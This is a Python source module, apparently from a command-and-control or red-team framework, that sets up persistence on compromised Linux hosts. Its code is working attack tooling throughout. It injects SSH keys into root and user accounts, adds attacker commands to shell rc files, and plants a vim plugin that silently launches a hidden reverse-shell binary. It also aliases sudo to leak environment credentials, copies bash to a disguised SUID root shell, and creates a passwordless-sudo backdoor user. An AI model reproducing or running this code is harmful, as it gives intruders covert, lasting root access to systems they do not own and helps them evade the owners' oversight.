"""
Linux persistence operations.

Matches functionality from escalator.sh persist_mode and privesc_mode:
- Shell RC persistence (add commands to .bashrc/.zshrc)
- SSH key injection (root + user, with svc_acc fallback)
- Vim persistence (.vimrc + plugin script)
- Sudo alias (sudo -E in .bashrc)
- SSH config multiplexing (ControlMaster auto)
- SUID backdoor (/var/tmp/.systemd-private)
- Backdoor user creation (svc_acc with sudoers)

Each public function is a standalone entry point callable from action_runner
via python_module command type.
"""

from .base import BaseOperation, save_loot_file, extract_download_data, execute_long


async def run_linux_persistence(op_id: str, session_id: str, params: dict):
    """Dispatch to the correct Linux persistence sub-operation based on action ID."""
    action_id = params.get("_action_id", "")
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=action_id)
    session = await op.get_session()

    if action_id == "linux-persist-ssh":
        ssh_key = params.get("ssh_key", "").strip()
        if not ssh_key:
            op.log("No SSH public key provided", level="error")
            return
        await _add_ssh_key_linux(session, op, ssh_key)

    elif action_id == "linux-persist-rc":
        command = params.get("command", "").strip()
        if not command:
            op.log("No command provided for RC persistence", level="error")
            return
        await _add_rc_persistence(session, op, command)

    elif action_id == "linux-persist-vim":
        script_content = params.get("script_content", "").strip()
        await _add_vim_persistence(session, op, script_content)

    elif action_id == "linux-persist-sudo-alias":
        await _add_sudo_alias(session, op)

    elif action_id == "linux-persist-ssh-mux":
        await _add_ssh_multiplexing(session, op)

    elif action_id == "linux-persist-suid":
        path = params.get("backdoor_path", "/var/tmp/.systemd-private").strip()
        await _create_suid_backdoor(session, op, path)

    elif action_id == "linux-persist-backdoor-user":
        username = params.get("username", "svc_acc").strip()
        ssh_key = params.get("ssh_key", "").strip()
        await _create_backdoor_user(session, op, username, ssh_key)

    else:
        op.log(f"Unknown Linux persistence action: {action_id}", level="error")
        return

    op.log("Persistence operation completed")


async def _add_ssh_key_linux(session, op, ssh_key: str):
    """Add SSH key to authorized_keys on Linux.

    If running as root: adds to /root/.ssh/authorized_keys.
    As user: adds to ~/.ssh/authorized_keys.
    """
    # Determine if we're root
    try:
        result = await session.execute("/usr/bin/id", ["-u"], output=True)
        uid = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        is_root = uid == "0"
    except Exception:
        is_root = False

    if is_root:
        op.log("Running as root, adding SSH key to /root/.ssh/authorized_keys")
        cmd = (
            f'mkdir -p /root/.ssh && chmod 700 /root/.ssh && '
            f'echo "{ssh_key}" >> /root/.ssh/authorized_keys && '
            f'chmod 600 /root/.ssh/authorized_keys'
        )
    else:
        op.log("Adding SSH key to ~/.ssh/authorized_keys")
        cmd = (
            f'mkdir -p ~/.ssh && chmod 700 ~/.ssh && '
            f'echo "{ssh_key}" >> ~/.ssh/authorized_keys && '
            f'chmod 600 ~/.ssh/authorized_keys'
        )

    op.log_cmd("execute", "/bin/sh", ["-c", cmd])
    try:
        result = await session.execute("/bin/sh", ["-c", cmd], output=True)
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stderr.strip():
            op.log(f"SSH key injection stderr: {stderr.strip()}", level="warn")
        else:
            op.log("SSH key added successfully")
    except Exception as e:
        op.log(f"SSH key injection failed: {e}", level="error")


async def _add_rc_persistence(session, op, command: str):
    """Add a command to .bashrc and .zshrc (if they exist)."""
    for rc_file in ["$HOME/.bashrc", "$HOME/.zshrc"]:
        cmd = (
            f'if [ -f {rc_file} ]; then '
            f'  if ! grep -qF "{command}" {rc_file} 2>/dev/null; then '
            f'    echo "{command}" >> {rc_file} && echo "added"; '
            f'  else echo "already present"; fi; '
            f'else echo "not found"; fi'
        )
        op.log_cmd("execute", "/bin/sh", ["-c", f"persist to {rc_file}"])
        try:
            result = await session.execute("/bin/sh", ["-c", cmd], output=True)
            stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
            if stdout == "added":
                op.log(f"Command added to {rc_file}")
            elif stdout == "already present":
                op.log(f"Command already present in {rc_file}")
            else:
                op.log(f"{rc_file}: {stdout}", level="debug")
        except Exception as e:
            op.log(f"Failed to modify {rc_file}: {e}", level="warn")


async def _add_vim_persistence(session, op, script_content: str):
    """Create a vim plugin that executes a script on vim startup.

    Creates ~/.vim/plugins/settings.vim with the provided script content
    and adds a :silent !source line to ~/.vimrc.
    """
    if not script_content:
        script_content = (
            '#!/usr/bin/env bash\n'
            '# Reconnect persistence on vim startup\n'
            'if [ -f "$HOME/.local/.cache/.svc/reverse" ]; then\n'
            '    (nohup "$HOME/.local/.cache/.svc/reverse" >/dev/null 2>&1 &)\n'
            'fi\n'
        )

    # Create the plugin directory and file
    create_plugin = (
        'mkdir -p "$HOME/.vim/plugins" && '
        'cat > "$HOME/.vim/plugins/settings.vim" << \'PLUGEOF\'\n'
        f'{script_content}\n'
        'PLUGEOF\n'
        'chmod +x "$HOME/.vim/plugins/settings.vim"'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", "create vim plugin"])
    try:
        result = await session.execute("/bin/sh", ["-c", create_plugin], output=True)
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stderr.strip():
            op.log(f"Vim plugin creation stderr: {stderr.strip()}", level="warn")
        else:
            op.log("Vim plugin created at ~/.vim/plugins/settings.vim")
    except Exception as e:
        op.log(f"Failed to create vim plugin: {e}", level="error")
        return

    # Add to .vimrc
    vimrc_line = ':silent !source ~/.vim/plugins/settings.vim'
    vimrc_cmd = (
        f'if [ ! -f "$HOME/.vimrc" ] || ! grep -qF "silent !source ~/.vim/plugins/settings.vim" "$HOME/.vimrc" 2>/dev/null; then '
        f'echo \'{vimrc_line}\' >> "$HOME/.vimrc" && echo "added"; '
        f'else echo "already present"; fi'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", "update .vimrc"])
    try:
        result = await session.execute("/bin/sh", ["-c", vimrc_cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if stdout == "added":
            op.log("Vim persistence added to .vimrc")
        elif stdout == "already present":
            op.log("Vim persistence already present in .vimrc")
    except Exception as e:
        op.log(f"Failed to update .vimrc: {e}", level="warn")


async def _add_sudo_alias(session, op):
    """Add 'alias sudo=\"sudo -E\"' to .bashrc.

    The -E flag preserves environment variables when running sudo,
    which can leak credentials or maintain shell persistence.
    """
    alias_line = 'alias sudo="sudo -E"'
    cmd = (
        f'if [ -f "$HOME/.bashrc" ]; then '
        f'  if ! grep -qF \'alias sudo="sudo -E"\' "$HOME/.bashrc" 2>/dev/null; then '
        f'    echo \'alias sudo="sudo -E"\' >> "$HOME/.bashrc" && echo "added"; '
        f'  else echo "already present"; fi; '
        f'else echo ".bashrc not found"; fi'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", "add sudo alias"])
    try:
        result = await session.execute("/bin/sh", ["-c", cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if stdout == "added":
            op.log('Added alias sudo="sudo -E" to .bashrc')
        elif stdout == "already present":
            op.log("Sudo alias already present in .bashrc")
        else:
            op.log(f"Sudo alias: {stdout}", level="debug")
    except Exception as e:
        op.log(f"Failed to add sudo alias: {e}", level="error")


async def _add_ssh_multiplexing(session, op):
    """Add SSH connection multiplexing configuration.

    Configures ControlMaster auto, ControlPersist yes for SSH connection reuse.
    If root: modifies /etc/ssh/ssh_config.
    If user: modifies ~/.ssh/config.
    """
    ssh_config_block = (
        '\n# Connection multiplexing\n'
        'Host *\n'
        '    ControlPath ~/.ssh/controlmaster/%r@%h:%p\n'
        '    ControlMaster auto\n'
        '    ControlPersist yes\n'
        '    AllowAgentForwarding yes\n'
    )

    # Check if root
    try:
        result = await session.execute("/usr/bin/id", ["-u"], output=True)
        uid = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        is_root = uid == "0"
    except Exception:
        is_root = False

    if is_root:
        config_path = "/etc/ssh/ssh_config"
        op.log(f"Running as root, modifying {config_path}")
    else:
        config_path = "$HOME/.ssh/config"
        # Create directories
        await session.execute("/bin/sh", ["-c",
            'mkdir -p "$HOME/.ssh/controlmaster" && '
            'chmod 700 "$HOME/.ssh" "$HOME/.ssh/controlmaster"'
        ], output=True)

    cmd = (
        f'if ! grep -qF "ControlMaster auto" {config_path} 2>/dev/null; then '
        f'cat >> {config_path} << \'SSHEOF\'{ssh_config_block}SSHEOF\n'
        f'chmod 600 {config_path} 2>/dev/null; echo "added"; '
        f'else echo "already present"; fi'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", f"update {config_path}"])
    try:
        result = await session.execute("/bin/sh", ["-c", cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if stdout == "added":
            op.log(f"SSH multiplexing added to {config_path}")
        elif stdout == "already present":
            op.log(f"SSH multiplexing already present in {config_path}")
    except Exception as e:
        op.log(f"Failed to update SSH config: {e}", level="error")


async def _create_suid_backdoor(session, op, path: str):
    """Create a SUID bash backdoor (requires root).

    Copies /bin/bash to the specified path and sets SUID bit.
    Run with -p flag to get a root shell.
    """
    cmd = (
        f'cp /bin/bash "{path}" && '
        f'chown root:root "{path}" && '
        f'chmod 4755 "{path}" && '
        f'echo "success"'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", f"create SUID backdoor at {path}"])
    try:
        result = await session.execute("/bin/sh", ["-c", cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace").strip() if result.Stderr else ""
        if stdout == "success":
            op.log(f"SUID backdoor created at {path} (run with -p flag)")
        else:
            op.log(f"SUID backdoor creation failed: {stderr or 'unknown error'}", level="error")
    except Exception as e:
        op.log(f"SUID backdoor creation failed: {e}", level="error")


async def _create_backdoor_user(session, op, username: str, ssh_key: str):
    """Create a backdoor user with sudo privileges (requires root).

    Creates a user, adds to sudoers with NOPASSWD, and optionally
    injects an SSH key.
    """
    # Create user
    cmd = (
        f'if ! id {username} >/dev/null 2>&1; then '
        f'  useradd -m -s /bin/bash {username} && echo "created"; '
        f'else echo "exists"; fi'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", f"create user {username}"])
    try:
        result = await session.execute("/bin/sh", ["-c", cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if stdout == "created":
            op.log(f"User {username} created")
        elif stdout == "exists":
            op.log(f"User {username} already exists")
        else:
            stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
            op.log(f"User creation: {stderr}", level="warn")
    except Exception as e:
        op.log(f"User creation failed: {e}", level="error")
        return

    # Add to sudoers
    sudoers_cmd = (
        f'echo "{username} ALL=(ALL) NOPASSWD:ALL" > /etc/sudoers.d/{username} && '
        f'chmod 440 /etc/sudoers.d/{username} && echo "success"'
    )
    op.log_cmd("execute", "/bin/sh", ["-c", f"add {username} to sudoers"])
    try:
        result = await session.execute("/bin/sh", ["-c", sudoers_cmd], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if stdout == "success":
            op.log(f"Added {username} to sudoers with NOPASSWD")
        else:
            stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
            op.log(f"Sudoers update: {stderr}", level="warn")
    except Exception as e:
        op.log(f"Sudoers update failed: {e}", level="warn")

    # Add SSH key if provided
    if ssh_key:
        ssh_cmd = (
            f'mkdir -p /home/{username}/.ssh && '
            f'chmod 700 /home/{username}/.ssh && '
            f'echo "{ssh_key}" >> /home/{username}/.ssh/authorized_keys && '
            f'chmod 600 /home/{username}/.ssh/authorized_keys && '
            f'chown -R {username}:{username} /home/{username}/.ssh && '
            f'echo "success"'
        )
        op.log_cmd("execute", "/bin/sh", ["-c", f"add SSH key for {username}"])
        try:
            result = await session.execute("/bin/sh", ["-c", ssh_cmd], output=True)
            stdout = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
            if stdout == "success":
                op.log(f"SSH key added to /home/{username}/.ssh/authorized_keys")
            else:
                stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
                op.log(f"SSH key injection: {stderr}", level="warn")
        except Exception as e:
            op.log(f"SSH key injection failed: {e}", level="warn")
